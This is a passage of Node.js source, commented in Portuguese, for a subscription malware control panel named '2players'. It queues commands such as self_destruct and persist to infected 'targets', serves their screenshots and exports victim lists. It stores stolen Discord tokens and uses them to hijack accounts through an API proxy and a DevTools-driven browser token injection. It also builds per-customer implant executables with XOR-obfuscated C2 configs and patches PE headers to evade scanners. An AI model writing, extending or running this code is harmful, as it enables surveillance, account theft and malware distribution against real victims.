    const asciiName = filename.replace(/[^\x20-\x7e]/g, '_').replace(/["\\]/g, '_');
    log_event('clone', null, `${tenant.id} ${filename} ${clone.length} bytes ${builtClone.mode}` + (builtClone.binderError ? ` fallback=${builtClone.binderError}` : ''));
    res.writeHead(200, {
      'Content-Type': 'application/octet-stream',
      'Content-Length': clone.length,
      'Content-Disposition': 'attachment; filename="' + asciiName + '"; filename*=UTF-8\'\'' + encodeURIComponent(filename),
      'X-2P-Clone-Mode': builtClone.mode,
      'Cache-Control': 'no-store',
    });
    res.end(clone);
  } catch (error) {
    json_response(res, 500, { ok: false, error: String(error && error.message ? error.message : error).slice(0, 400) });
  }
}

// Comandos de alto impacto exigem um segundo passo server-side: o operador
// pede um nonce em /api/client/confirm, que fica vinculado ao usuario, alvo,
// tipo e payload, vale 60 s e so pode ser usado uma vez. O POST do comando
// precisa traze-lo em confirm. Sem isso a fila recusa, mesmo chamando a API
// direto, sem passar pelos dialogos do HTML.
const CONFIRM_REQUIRED = new Set([
  'self_destruct', 'uninstall', 'power', 'migrate', 'clean', 'update',
  'persist', 'hardening_config',
]);
const CONFIRM_TOKENS = new Map();
const CONFIRM_TTL_MS = 60000;

function handle_client_confirm(req, res) {
  const view = req.view || { tenant_id: null };
  if (view.role === 'viewer') return json_response(res, 403, { error: 'somente leitura' });
  return read_json(req).then((body) => {
    const client = String(body.client || '');
    const type = String(body.type || '');
    if (!client || !type) {
      json_response(res, 400, { error: 'missing command fields' });
      return;
    }
    const agent = sql.agent_get.get(client);
    if (!agent || !owns_agent(view, client)) {
      json_response(res, 404, { queued: false });
      return;
    }
    const now = Date.now();
    for (const [key, value] of CONFIRM_TOKENS) {
      if (!value || value.expires < now) CONFIRM_TOKENS.delete(key);
    }
    if (CONFIRM_TOKENS.size > 2000) {
      const first = CONFIRM_TOKENS.keys().next().value;
      if (first) CONFIRM_TOKENS.delete(first);
    }
    const token = crypto.randomBytes(18).toString('hex');
    CONFIRM_TOKENS.set(token, {
      user_id: view.user_id || '',
      client,
      type,
      payload: JSON.stringify(body.payload ?? {}),
      expires: now + CONFIRM_TTL_MS,
    });
    json_response(res, 200, { ok: true, confirm: token, expires_in_ms: CONFIRM_TTL_MS });
  });
}

function handle_command(req, res) {
  const view = req.view || { tenant_id: null };
  // papel viewer e somente leitura: nao enfileira comando
  if (view.role === 'viewer') return json_response(res, 403, { error: 'somente leitura' });
  return read_json(req).then((body) => {
    const client = String(body.client || '');
    const type = String(body.type || '');
    if (!client || !type) {
      json_response(res, 400, { error: 'missing command fields' });
      return;
    }
    const agent = sql.agent_get.get(client);
    if (!agent || !owns_agent(view, client)) {
      json_response(res, 404, { queued: false });
      return;
    }
    const id = `${Date.now().toString(36)}-${crypto.randomBytes(3).toString('hex')}`;
    const payload = JSON.stringify(body.payload ?? {});
    const now = Date.now();
    if (CONFIRM_REQUIRED.has(type)) {
      const confirm = typeof body.confirm === 'string' ? body.confirm : '';
      const token = confirm ? CONFIRM_TOKENS.get(confirm) : null;
      if (!token) {
        json_response(res, 428, { error: 'confirmacao server-side exigida', confirm_required: true });
        return;
      }
      CONFIRM_TOKENS.delete(confirm);
      if (token.expires < now || token.user_id !== (view.user_id || '') ||
          token.client !== client || token.type !== type || token.payload !== payload) {
        json_response(res, 403, { error: 'confirmacao invalida ou expirada', confirm_required: true });
        return;
      }
    }
    sql.command_add.run(id, client, type, payload, now, now + CONFIG.command_ttl_ms);
    if (type === 'remote_start') sql.agent_remote.run(1, client);
    if (type === 'remote_stop') sql.agent_remote.run(0, client);
    log_event('comando', client, type);
    json_response(res, 200, { request_id: id });
  });
}

function handle_client_result(req, res, url) {
  const view = req.view || { tenant_id: null };
  const id = String(url.searchParams.get('id') || '');
  const row = sql.command_find.get(id);
  if (row && !owns_agent(view, row.agent_id)) {
    json_response(res, 404, { pending: false, error: 'unknown command' });
    return;
  }
  if (!row) {
    // Comando inexistente: antes respondia "pending", o que deixava o operador
    // esperando para sempre quando o id estava errado.
    json_response(res, 404, { pending: false, error: 'comando nao encontrado' });
    return;
  }
  if (row.result === null) {
    // Comando orfao (agente morreu ou saiu da rede): o poll do agente ja descarta
    // o que venceu, mas o operador ficava em "pendente" para sempre. Aqui o TTL
    // vira resposta explicita.
    const expira = Number(row.expires_at || 0);
    if (expira > 0 && expira < Date.now()) {
      json_response(res, 200, { pending: false, ok: false, error: 'comando expirou' });
      return;
    }
    json_response(res, 200, { pending: true });
    return;
  }
  let parsed = null;
  try {
    parsed = JSON.parse(row.result);
  } catch {
    parsed = row.result;
  }
  if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) {
    json_response(res, 200, { pending: false, ...parsed });
  } else {
    json_response(res, 200, { pending: false, value: parsed });
  }
}

function handle_client_screen(req, res, url) {
  const view = req.view || { tenant_id: null };
  const client = String(url.searchParams.get('client') || '');
  if (!owns_agent(view, client)) {
    text_response(res, 404, 'no frame for client');
    return;
  }
  // memoria primeiro (sempre o ultimo quadro), banco como reserva
  const live = STREAM.latest_frame(client);
  if (live && live.data) {
    binary_response(res, 200, live.data, 'image/jpeg');
    return;
  }
  const row = sql.frame_get.get(client);
  if (!row) {
    text_response(res, 404, 'no frame for client');
    return;
  }
  binary_response(res, 200, Buffer.from(row.data), 'image/png');
}

function handle_client_detail(req, res, url) {
  const view = req.view || { tenant_id: null };
  const client = String(url.searchParams.get('client') || '');
  const agent = sql.agent_get.get(client);
  if (!agent || !owns_agent(view, client)) {
    json_response(res, 404, { error: 'unknown client' });
    return;
  }
  const commands = db
    .prepare('SELECT id, type, created_at, delivered_at, result_at FROM commands WHERE agent_id = ? ORDER BY created_at DESC LIMIT 40')
    .all(client)
    .map((row) => ({
      id: row.id,
      type: row.type,
      created_at: iso(row.created_at),
      delivered: Boolean(row.delivered_at),
      answered: Boolean(row.result_at),
    }));
  json_response(res, 200, { client: agent_public(agent), commands });
}

function handle_status(req, res) {
  const view = req.view || { tenant_id: null };
  const mine = scoped_agents(view).length;
  json_response(res, 200, {
    panel: '2players',
    version: VERSION,
    started_at: iso(runtime.started_at),
    uptime_seconds: Math.round((Date.now() - runtime.started_at) / 1000),
    db_path: view.role === 'root' ? DB_PATH : '',
    db_bytes: view.role === 'root' && fs.existsSync(DB_PATH) ? fs.statSync(DB_PATH).size : 0,
    public_url: runtime.public_url,
    published_url: runtime.published_url,
    last_publish: runtime.last_publish ? iso(runtime.last_publish) : '',
    rendezvous_topic: CONFIG.topic,
    online_window_ms: CONFIG.online_window_ms,
    host: view.role === 'root' ? os.hostname() : '',
    agents: mine,
    role: view.role,
    sync: view.role === 'root' ? SYNC.state : '',
    sync_url: view.role === 'root' ? SYNC.url : '',
    sync_last_push: view.role === 'root' && SYNC.last_push ? iso(SYNC.last_push) : '',
    sync_last_pull: view.role === 'root' && SYNC.last_pull ? iso(SYNC.last_pull) : '',
    sync_error: view.role === 'root' ? SYNC.last_error : '',
  });
}

// CSV: escapa aspas, virgulas e quebras de linha (padrao RFC 4180). Sem isso
// uma janela ativa com virgula desalinha a planilha inteira.
function csv_campo(valor) {
  const texto = valor === null || valor === undefined ? '' : String(valor);
  return /[",\r\n]/.test(texto) ? '"' + texto.replace(/"/g, '""') + '"' : texto;
}

function handle_export(req, res, url) {
  const view = req.view || { tenant_id: null };
  const mine = new Set(scoped_agents(view).map((row) => row.id));
  const keep = (rows) => rows.filter((row) => mine.has(String(row.agent_id || '')));
  const formato = String((url && url.searchParams.get('formato')) || 'json').toLowerCase();
  const tipo = String((url && url.searchParams.get('tipo')) || '').toLowerCase();
  const stamp = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19);

  // CSV dos alvos: o formato que abre no Excel sem conversao.
  if (formato === 'csv') {
    const colunas = ['id', 'name', 'computer', 'user', 'ip', 'public_ip', 'country', 'os',
      'cam', 'ver', 'active_window', 'install_date', 'first_seen', 'last_seen', 'beat_count'];
    const linhas = scoped_agents(view).map((row) => colunas.map((coluna) => csv_campo(row[coluna])).join(','));
    const texto = colunas.join(',') + '\r\n' + linhas.join('\r\n') + '\r\n';
    return binary_response(
      res, 200, Buffer.from(texto, 'utf8'), 'text/csv; charset=utf-8',
      `alvos-${stamp}.csv`
    );
  }

  const payload = {
    exported_at: iso(Date.now()),
    version: VERSION,
    agents: scoped_agents(view),
    opens: keep(db.prepare('SELECT * FROM opens ORDER BY id ASC').all()),
    commands: keep(db.prepare('SELECT * FROM commands ORDER BY created_at ASC').all()),
    events: keep(db.prepare('SELECT * FROM events ORDER BY id ASC').all()),
    tombstones: sql.tombstone_all.all().filter((row) => mine.has(String(row.id))),
    ip_history: sql.ip_export.all().filter((row) => mine.has(String(row.agent_id))),
  };
  // ?tipo=alvos|opens|commands|events devolve so aquela parte (util para
  // planilhar o historico sem carregar o dump inteiro).
  const recorte = tipo && typeof payload[tipo] !== 'undefined'
    ? { exported_at: payload.exported_at, version: payload.version, [tipo]: payload[tipo] }
    : payload;
  binary_response(
    res,
    200,
    Buffer.from(JSON.stringify(recorte, null, 2), 'utf8'),
    'application/json',
    `nexus-export-${stamp}.json`
  );
}

// Painel de saude do que protege a lista. Se qualquer um destes numeros cair
// para zero, a promessa "nunca perder alvo" esta quebrada e da para ver aqui.
function handle_health(req, res) {
  const view = req.view || { tenant_id: null };
  const backups = fs.existsSync(BACKUP_DIR)
    ? fs.readdirSync(BACKUP_DIR).filter((name) => name.endsWith('.enc')).length
    : 0;
  let mirror_bytes = 0;
  let mirror_at = '';
  try {
    const stat = fs.statSync(MIRROR_PATH);
    mirror_bytes = stat.size;
    mirror_at = iso(stat.mtimeMs);
  } catch {
    mirror_bytes = 0;
  }
  json_response(res, 200, {
    ok: true,
    panel: '2players',
    version: VERSION,
    agents: scoped_agents(view).length,
    tombstones: sql.tombstone_all.all().length,
    backups,
    backup_keep: CONFIG.backup_keep,
    mirror_bytes,
    mirror_at,
    mirror_path: MIRROR_PATH,
    db_path: DB_PATH,
    db_bytes: fs.existsSync(DB_PATH) ? fs.statSync(DB_PATH).size : 0,
    sessions: Number(db.prepare('SELECT COUNT(*) AS n FROM auth_sessions').get().n) || 0,
    sync: { state: SYNC.state, url: SYNC.url, last_push: iso(SYNC.last_push), last_pull: iso(SYNC.last_pull) },
    rendezvous: {
      // topico so para o root: assinante nao precisa saber o canal publico
      topic: (req.view && req.view.tenant_id === null) ? CONFIG.topic : '',
      topic_set: Boolean(CONFIG.topic),
      seq: Number(meta_get('rendezvous_seq', '0')) || 0,
      public_url: runtime.public_url,
      published_url: runtime.published_url,
      last_publish: iso(runtime.last_publish),
    },
    command_ttl_ms: CONFIG.command_ttl_ms,
    session_ttl_ms: CONFIG.session_ttl_ms,
  });
}

// Trocar de IP nao cria alvo novo: aqui esta o rastro de todo IP que cada
// MachineGuid ja usou, mais recente primeiro.
function handle_client_ips(req, res, url) {
  const view = req.view || { tenant_id: null };
  const client = String(url.searchParams.get('client') || '');
  if (!client) return json_response(res, 400, { error: 'missing client' });
  if (!owns_agent(view, client)) return json_response(res, 404, { error: 'unknown client' });
  const rows = sql.ip_all.all(client).map((row) => ({
    ip: row.ip,
    country: row.country || '',
    first_seen: iso(row.seen_at),
  }));
  const agent = sql.agent_get.get(client);
  json_response(res, 200, {
    client,
    current_ip: agent ? agent.public_ip || '' : '',
    history: rows,
  });
}

// ---------------------------------------------------------------- discord
// O botao "Login Discord" abre a conta do alvo com o token que o agente
// capturou. O navegador nao consegue falar com discord.com/api direto (CORS e
// o token), entao o painel faz a ponte. O token nunca vai para o log.

const DISCORD_API = 'https://discord.com/api/v9';
const DISCORD_UA =
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 ' +
  '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';

// O caminho vem do navegador: aceita so caminho de API do Discord, nunca URL
// absoluta nem volta de diretorio isso e o que impede o proxy de virar SSRF.
function discord_path_ok(path) {
  if (!path || path.length > 400) return false;
  if (!path.startsWith('/')) return false;
  if (path.includes('://') || path.includes('..') || path.startsWith('//')) {
    return false;
  }
  return /^\/[A-Za-z0-9_\-./?=&%:@!]*$/.test(path);
}

async function handle_discord_request(req, res) {
  let body = {};
  try {
    body = await read_json(req);
  } catch {
    body = {};
  }
  const token = String(body.token || '').trim();
  const method = String(body.method || 'GET').toUpperCase();
  const path = String(body.path || '/users/@me');

  if (!token) return json_response(res, 400, { ok: false, error: 'token ausente' });
  if (!discord_path_ok(path)) {
    return json_response(res, 400, { ok: false, error: 'caminho invalido' });
  }
  if (!['GET', 'POST', 'PATCH', 'PUT', 'DELETE'].includes(method)) {
    return json_response(res, 400, { ok: false, error: 'metodo invalido' });
  }

  const headers = {
    Authorization: token,
    'Content-Type': 'application/json',
    'User-Agent': DISCORD_UA,
    'X-Discord-Locale': 'pt-BR',
    'Accept-Language': 'pt-BR,pt;q=0.9,en;q=0.8',
  };
  // cabecalhos extra que a pagina manda (X-Super-Properties em especial: sem ele
  // o Discord responde "atualize seu app" + captcha em qualquer escrita de conta)
  if (body.headers && typeof body.headers === 'object') {
    for (const [name, value] of Object.entries(body.headers)) {
      if (!/^x-[a-z0-9-]{1,40}$/i.test(name)) continue;
      if (/^x-forwarded/i.test(name)) continue;
      headers[name] = String(value).slice(0, 4096);
    }
  }
  const init = { method, headers, signal: AbortSignal.timeout(20_000) };
  if (method !== 'GET' && method !== 'DELETE') {
    init.body = JSON.stringify(body.body ?? {});
  }

  try {
    const response = await fetch(`${DISCORD_API}${path}`, init);
    const text = await response.text();
    let retry_after = 0;
    try {
      const parsed = JSON.parse(text || '{}');
      retry_after = Number(parsed.retry_after) || 0;
    } catch {
      retry_after = 0;
    }
    json_response(res, 200, {
      ok: response.ok,
      status: response.status,
      retry_after,
      body: text.slice(0, 2 * 1024 * 1024),
    });
  } catch (error) {
    json_response(res, 200, {
      ok: false,
      status: 0,
      body: '',
      error: String((error && error.message) || error),
    });
  }
}

// ---------------------------------------------------------------- navegador
// Toda escrita de CONTA no Discord (perfil, senha, email, 2FA) cai em hCaptcha
// quando o pedido nao vem de um navegador de verdade testado com varios
// client_build_number e cabecalhos: o Discord responde sempre
// 400 {"captcha_key":["Voce precisa atualizar seu app"]}.
//
// A saida e usar um navegador real: abre o Chrome com perfil temporario, injeta
// o token no localStorage de discord.com e deixa a janela logada na conta. Ali
// o cliente oficial roda com impressao digital de navegador, sem captcha para o
// que e rotina e com o captcha resolvivel por um humano quando aparecer.

const CHROME_PATHS = [
  'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
  'C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe',
  'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
  'C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe',
];

function browser_executable() {
  const local = process.env.LOCALAPPDATA || '';
  const candidates = CHROME_PATHS.slice();
  if (local) {
    candidates.unshift(path.join(local, 'Google', 'Chrome', 'Application', 'chrome.exe'));
  }
  for (const candidate of candidates) {
    try {
      if (fs.existsSync(candidate)) return candidate;
    } catch {
      /* proximo */
    }
  }
  return '';
}

const sleep_ms = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

async function http_json(url) {
  try {
    const response = await fetch(url, { signal: AbortSignal.timeout(1500) });
    if (!response.ok) return null;
    return await response.json();
  } catch {
    return null;
  }
}

class cdp_session {
  constructor(ws) {
    this.ws = ws;
    this.next_id = 0;
    this.pending = new Map();
  }

  static async open(url) {
    const ws = new WebSocket(url);
    await new Promise((resolve, reject) => {
      const timer = setTimeout(() => reject(new Error('devtools timeout')), 8000);
      ws.addEventListener('open', () => {
        clearTimeout(timer);
        resolve();
      }, { once: true });
      ws.addEventListener('error', () => {
        clearTimeout(timer);
        reject(new Error('devtools recusou a conexao'));
      }, { once: true });
    });
    const session = new cdp_session(ws);
    ws.addEventListener('message', (event) => {
      let message = null;
      try {
        message = JSON.parse(String(event.data));
      } catch {
        return;
      }
      const entry = session.pending.get(message.id);
      if (!entry) return;
      session.pending.delete(message.id);
      if (message.error) entry.reject(new Error(message.error.message || 'erro cdp'));
      else entry.resolve(message.result);
    });
    return session;
  }

  send(method, params = {}) {
    const id = ++this.next_id;
    this.ws.send(JSON.stringify({ id, method, params }));
    return new Promise((resolve, reject) => {
      this.pending.set(id, { resolve, reject });
      setTimeout(() => {
        if (this.pending.delete(id)) reject(new Error(method + ' sem resposta'));
      }, 20000);
    });
  }

  async evaluate(expression) {
    const result = await this.send('Runtime.evaluate', {
      expression,
      returnByValue: true,
      awaitPromise: true,
    });
    return result && result.result ? result.result.value : null;
  }

  close() {
    try {
      this.ws.close();
    } catch {
      /* ja fechou */
    }
  }
}

function injection_line(token) {
  return "localStorage.setItem('token', JSON.stringify(" + JSON.stringify(token) +
    ")); location.href='https://discord.com/app';";
}

async function handle_discord_browser(req, res) {
  const body = await read_json(req);
  const token = String(body.token || '').trim();
  if (!token) return json_response(res, 400, { ok: false, error: 'token ausente' });

  const exe = browser_executable();
  if (!exe) {
    return json_response(res, 200, {
      ok: false,
      error: 'nenhum Chrome/Edge encontrado nesta maquina',
      fallback: injection_line(token),
    });
  }

  const port = 9400 + crypto.randomInt(0, 180);
  const profile = fs.mkdtempSync(path.join(os.tmpdir(), '2p-browser-'));
  try {
    const child = spawn(exe, [
      `--remote-debugging-port=${port}`,
      `--user-data-dir=${profile}`,
      '--no-first-run',
      '--no-default-browser-check',
      '--disable-features=Translate,AutofillServerCommunication',
      '--window-size=1280,860',
      'https://discord.com/login',
    ], { detached: true, stdio: 'ignore' });
    child.unref();
  } catch (error) {
    return json_response(res, 200, {
      ok: false,
      error: 'nao consegui abrir o navegador: ' + String((error && error.message) || error),
      fallback: injection_line(token),
    });
  }

  let version = null;
  for (let i = 0; i < 80 && !version; ++i) {
    version = await http_json(`http://127.0.0.1:${port}/json/version`);
    if (!version) await sleep_ms(250);
  }
  if (!version) {
    return json_response(res, 200, {
      ok: false,
 error: 'o navegador abriu mas nao exportou: abra o DevTools no alvo',
      fallback: injection_line(token),
    });
  }

  let target = null;
  for (let i = 0; i < 48 && !target; ++i) {
    const list = await http_json(`http://127.0.0.1:${port}/json/list`);
    target = (list || []).find(
      (row) => row.type === 'page' && /discord\.com/.test(String(row.url || ''))
    );
    if (!target) await sleep_ms(250);
  }
  if (!target || !target.webSocketDebuggerUrl) {
    return json_response(res, 200, {
      ok: false,
      error: 'a aba do Discord nao abriu',
      fallback: injection_line(token),
    });
  }

  let session = null;
  try {
    session = await cdp_session.open(target.webSocketDebuggerUrl);
    await session.send('Runtime.enable');
    await session.send('Page.enable');
    // a aba pode estar em about:blank mesmo aparecendo discord.com na lista:
    // navega explicitamente e espera o documento ser de discord.com
    try {
      await session.send('Page.navigate', { url: 'https://discord.com/login' });
    } catch {
      /* a navegacao anterior pode ter vencido */
    }
    let origin = '';
    for (let i = 0; i < 100; ++i) {
      origin = String((await session.evaluate('location.origin')) || '');
      if (origin.includes('discord.com')) break;
      await sleep_ms(250);
    }
    if (!origin.includes('discord.com')) {
      return json_response(res, 200, {
        ok: false,
        error: 'a aba nao chegou em discord.com (origem: ' + origin + ')',
        fallback: injection_line(token),
      });
    }
    // espera o cliente carregar de verdade antes de injetar
    for (let i = 0; i < 60; ++i) {
      const ready = await session.evaluate('document.readyState');
      if (ready === 'complete') break;
      await sleep_ms(250);
    }

    await session.evaluate(injection_line(token));

    let state = null;
    for (let i = 0; i < 60; ++i) {
      await sleep_ms(500);
      state = await session.evaluate('({path: location.pathname, ready: document.readyState})');
      if (state && typeof state.path === 'string' && state.path.startsWith('/channels')) break;
    }
    const logged = Boolean(state && typeof state.path === 'string' &&
      state.path.startsWith('/channels'));

    // foto da janela: prova visual de que a conta abriu no navegador
    let screenshot = '';
    if (logged) {
      try {
        await session.send('Page.enable');
        const shot = await session.send('Page.captureScreenshot', { format: 'png' });
        if (shot && shot.data) {
          const target_png = path.join(CONFIG.data_dir, 'discord-login.png');
          fs.writeFileSync(target_png, Buffer.from(shot.data, 'base64'));
          screenshot = target_png;
        }
      } catch {
        screenshot = '';
      }
    }

    json_response(res, 200, {
      ok: logged,
      logged,
      path: state ? state.path : '',
      port,
      profile,
      screenshot,
      error: logged ? '' :
 'a janela abriu mas o Discord nao entrou: token invalido ou login com captcha',
    });
  } catch (error) {
    json_response(res, 200, {
      ok: false,
      error: String((error && error.message) || error),
      fallback: injection_line(token),
    });
  } finally {
    if (session) session.close();
  }
}

function handle_discord_token(req, res, url) {
  if (req.method === 'POST') {
    return read_json(req).then((body) => {
      const client = String(body.client || '');
      const token = String(body.token || '').trim();
      if (client && sql.agent_get.get(client) && !owns_agent(req.view, client)) {
        json_response(res, 404, { ok: false, error: 'cliente desconhecido' });
        return;
      }
      if (!client || !token) {
        json_response(res, 400, { ok: false, error: 'client e token obrigatorios' });
        return;
      }
      sql.discord_token_put.run(client, atrest_enc(token), Date.now());
      log_event('discord', client, 'token valido salvo');
      json_response(res, 200, { ok: true });
    });
  }
  const client = String(url.searchParams.get('client') || '');
  if (!client) return json_response(res, 400, { ok: false, error: 'missing client' });
  const row = sql.discord_token_get.get(client);
  if (!row) return json_response(res, 200, { ok: false, token: '', saved_at: '' });
  json_response(res, 200, {
    ok: true,
    token: atrest_dec(row.token),
    saved_at: iso(row.saved_at),
  });
}

// ---------------------------------------------------------------- build
// Um .exe por mensalista, sem recompilar: o loader le o JSON anexado no fim do
// proprio arquivo e sobe o agente com o token e a URL do dono daquele build.

// Marca do rodape: 8 bytes crus (nao um ASCII que qualquer YARA casa).
const BUILD_MAGIC = Buffer.from([0x8e, 0x31, 0xc7, 0x52, 0x0b, 0xa4, 0x6f, 0xd9]);

// A config (URL do painel + token do assinante) nao pode viajar em texto puro
// dentro do exe: quem abrir o arquivo veria o C2 e a credencial.
function xor_config(buffer) {
  const out = Buffer.allocUnsafe(buffer.length);
  for (let i = 0; i < buffer.length; i += 1) {
    out[i] = buffer[i] ^ ((i * 167 + 0x5a) & 0xff);
  }
  return out;
}

function base_exe_path() {
  return path.join(CONFIG.data_dir, 'base.exe');
}

// Certificado de cliente mTLS por login. Um assinante = um login = um cert.
// O PFX fica em data/c2-clients/<tenant>.pfx e a impressao digital na tabela;
// revogar/rotacionar invalida o loader antigo no servidor.
function openssl_bin() {
  const candidates = [
    process.env.OPENSSL_BIN,
    '/usr/bin/openssl',
    'C:\\Program Files\\Git\\usr\\bin\\openssl.exe',
    'C:\\Program Files\\Git\\mingw64\\bin\\openssl.exe',
    'C:\\msys64\\usr\\bin\\openssl.exe',
  ];
  for (const candidate of candidates) {
    if (candidate && fs.existsSync(candidate)) return candidate;
  }
  return process.platform === 'win32' ? 'openssl.exe' : 'openssl';
}

function ensure_tenant_cert(tenant) {
  if (!tenant || !tenant.id) return { ok: false, error: 'tenant invalido' };
  // Janela de migracao: sem mTLS nao ha certificado de cliente a emitir.
  if (CONFIG.legacy_c2) return { ok: true, pfx: '' };
  if (Number(tenant.c2_cert_revoked || 0) === 1) {
    return { ok: false, error: 'certificado mTLS revogado; rotacione o certificado' };
  }
  const dir = path.join(CONFIG.data_dir, 'c2-clients');
  const pfxPath = path.join(dir, `${tenant.id}.pfx`);
  if (tenant.c2_cert_fp && fs.existsSync(pfxPath)) {
    return { ok: true, pfx: fs.readFileSync(pfxPath).toString('base64') };
  }
  const caCert = path.join(CONFIG.data_dir, 'c2-ca.crt');
  const caKey = path.join(CONFIG.data_dir, 'c2-ca.key');
  if (!fs.existsSync(caCert) || !fs.existsSync(caKey)) {
    return { ok: false, error: 'CA de cliente ausente em data/c2-ca.crt/.key' };
  }
  const pass = CONFIG.c2_client_pass || '';
  let tmp = '';
  try {
    fs.mkdirSync(dir, { recursive: true });
    tmp = fs.mkdtempSync(path.join(os.tmpdir(), '2p-c2-'));
    const key = path.join(tmp, 'client.key');
    const csr = path.join(tmp, 'client.csr');
    const crt = path.join(tmp, 'client.crt');
    const ext = path.join(tmp, 'client.ext');
    fs.writeFileSync(ext, 'basicConstraints=CA:FALSE\nkeyUsage=digitalSignature\nextendedKeyUsage=clientAuth\n');
    const openssl = openssl_bin();
    execFileSync(openssl, ['req', '-newkey', 'rsa:2048', '-nodes',
      '-keyout', key, '-out', csr, '-subj', `/CN=2PLAYERS login ${tenant.id}/O=2PLAYERS`], { stdio: 'ignore' });
    execFileSync(openssl, ['x509', '-req', '-in', csr, '-CA', caCert, '-CAkey', caKey,
      '-CAcreateserial', '-out', crt, '-days', '825', '-sha256', '-extfile', ext], { stdio: 'ignore' });
    execFileSync(openssl, ['pkcs12', '-export', '-out', pfxPath, '-inkey', key, '-in', crt,
      '-certfile', caCert, '-passout', `pass:${pass}`], { stdio: 'ignore' });
    fs.chmodSync(pfxPath, 0o600);
    const certPem = fs.readFileSync(crt, 'utf8');
    const fp = new crypto.X509Certificate(certPem).fingerprint256.replace(/:/g, '').toLowerCase();
    if (!/^[0-9a-f]{64}$/.test(fp)) throw new Error('fingerprint invalido');
    sql.tenant_c2_cert.run(fp, tenant.id);
    tenant.c2_cert_fp = fp;
    tenant.c2_cert_revoked = 0;
    return { ok: true, pfx: fs.readFileSync(pfxPath).toString('base64') };
  } catch (error) {
    return { ok: false, error: 'falha ao gerar certificado mTLS do login: ' + String(error && error.message ? error.message : error).slice(0, 160) };
  } finally {
    if (tmp) { try { fs.rmSync(tmp, { recursive: true, force: true }); } catch { /* ignora */ } }
  }
}

function build_tenant_exe(tenant, serverUrl) {
  const base = base_exe_path();
  if (!fs.existsSync(base)) return { ok: false, error: 'data/base.exe ausente (o dono precisa subir o FINALIZAD0.exe)' };
  const exe = fs.readFileSync(base);
  if (exe.length < 32 * 1024 || exe[0] !== 0x4d || exe[1] !== 0x5a) {
    return { ok: false, error: 'data/base.exe nao e um executavel valido' };
  }
  const tenantCert = ensure_tenant_cert(tenant);
  if (!tenantCert.ok) return tenantCert;
  // chave por implant: o exe leva um id e um segredo proprios. Sem o token do
  // assinante dentro do arquivo, um exe vazado nao vira acesso ao painel dele.
  const implantId = 'im_' + crypto.randomBytes(10).toString('hex');
  const implantSecret = crypto.randomBytes(32).toString('hex');
  sql.implant_add.run(implantId, tenant.id, atrest_enc(implantSecret), Date.now(), '');
  const clientPfx = tenantCert.pfx;
  const config = xor_config(Buffer.from(JSON.stringify({
    s: serverUrl,
    s2: CONFIG.c2_fallback_url || SYNC.url || '',
    e: [serverUrl, CONFIG.c2_fallback_url].filter(Boolean).join(','),
    t: implantId,
    k: implantSecret,
    i: tenant.id,
    n: tenant.name,
    b: Date.now(),
    p: tenant.tls_pin || CONFIG.c2_pins || '',
    c: clientPfx,
    w: CONFIG.c2_client_pass || '',
    // Atraso configuravel antes da coleta (segundos): rede primeiro.
    d: String(process.env.NEXUS_COLLECT_DELAY_SECONDS ?? 30),
  }), 'utf8'));
  // Sem overlay: estende a ultima secao para cobrir config+rodape. Para o
  // scanner, o arquivo deixa de ter bytes "colados no fim" (signal de packer).
  const sem_overlay = (() => {
    try {
      const e_lfanew = exe.readUInt32LE(0x3c);
      if (exe.readUInt32LE(e_lfanew) !== 0x00004550) return false;
      const secoes = exe.readUInt16LE(e_lfanew + 6);
      const opt_size = exe.readUInt16LE(e_lfanew + 20);
      const base = e_lfanew + 24 + opt_size;
      let ultima = -1;
      let fim_dados = 0;
      for (let i = 0; i < secoes; i += 1) {
        const off = base + i * 40;
        const raw_size = exe.readUInt32LE(off + 16);
        const raw_ptr = exe.readUInt32LE(off + 20);
        if (raw_ptr && raw_size && raw_ptr + raw_size <= exe.length) {
          if (raw_ptr + raw_size >= fim_dados) { fim_dados = raw_ptr + raw_size; ultima = off; }
        }
      }
      if (ultima < 0) return false;
      return { offset: ultima, fim: fim_dados, lfanew: e_lfanew, sectionAlign: exe.readUInt32LE(e_lfanew + 24 + 32) };
    } catch { return false; }
  })();
  const footer = Buffer.alloc(12);
  footer.writeUInt32LE(config.length, 0);
  BUILD_MAGIC.copy(footer, 4);
  const buffer = Buffer.concat([exe, config, footer]);
  if (sem_overlay && sem_overlay.fim === exe.length) {
    // cabecalho da ultima secao: SizeOfRawData em +16, VirtualSize em +8.
    // O SizeOfImage do cabecalho opcional precisa cobrir a secao estendida;
    // sem isso o Windows recusa o loader com ERROR_BAD_EXE_FORMAT quando o
    // config (+ PFX) passa da folga que existia na ultima secao.
    const extra = config.length + footer.length;
    const novo_raw = exe.readUInt32LE(sem_overlay.offset + 16) + extra;
    const virtual = exe.readUInt32LE(sem_overlay.offset + 8);
    const nova_virtual = Math.max(virtual, novo_raw);
    buffer.writeUInt32LE(novo_raw, sem_overlay.offset + 16);
    buffer.writeUInt32LE(nova_virtual, sem_overlay.offset + 8);
    const section_va = exe.readUInt32LE(sem_overlay.offset + 12);
    const align = sem_overlay.sectionAlign || 4096;
    const size_image_off = sem_overlay.lfanew + 24 + 56;
    const atual = exe.readUInt32LE(size_image_off);
    const necessario = Math.ceil((section_va + nova_virtual) / align) * align;
    if (necessario > atual) buffer.writeUInt32LE(necessario, size_image_off);
  }
  return { ok: true, buffer };
}

function handle_build(req, res, url) {
  return read_json(req).then((body) => {
    if (req.view && req.view.role === 'viewer') {
      return json_response(res, 403, { ok: false, error: 'somente leitura' });
    }
    const wanted = String(body.tenant || '');
    let tenant = null;
    if (req.view.role === 'root') {
      if (!wanted) return json_response(res, 400, { ok: false, error: 'informe o tenant' });
      tenant = sql.tenant_get.get(wanted);
    } else {
      tenant = sql.tenant_get.get(req.view.tenant_id);
    }
    if (!tenant) return json_response(res, 404, { ok: false, error: 'tenant desconhecido' });
    if (!tenant_active(tenant)) return json_response(res, 403, { ok: false, error: 'assinatura vencida' });

    const serverUrl = runtime.public_url || meta_get('public_url', '') || CONFIG.public_url;
    if (!serverUrl) {
      return json_response(res, 400, {
        ok: false,
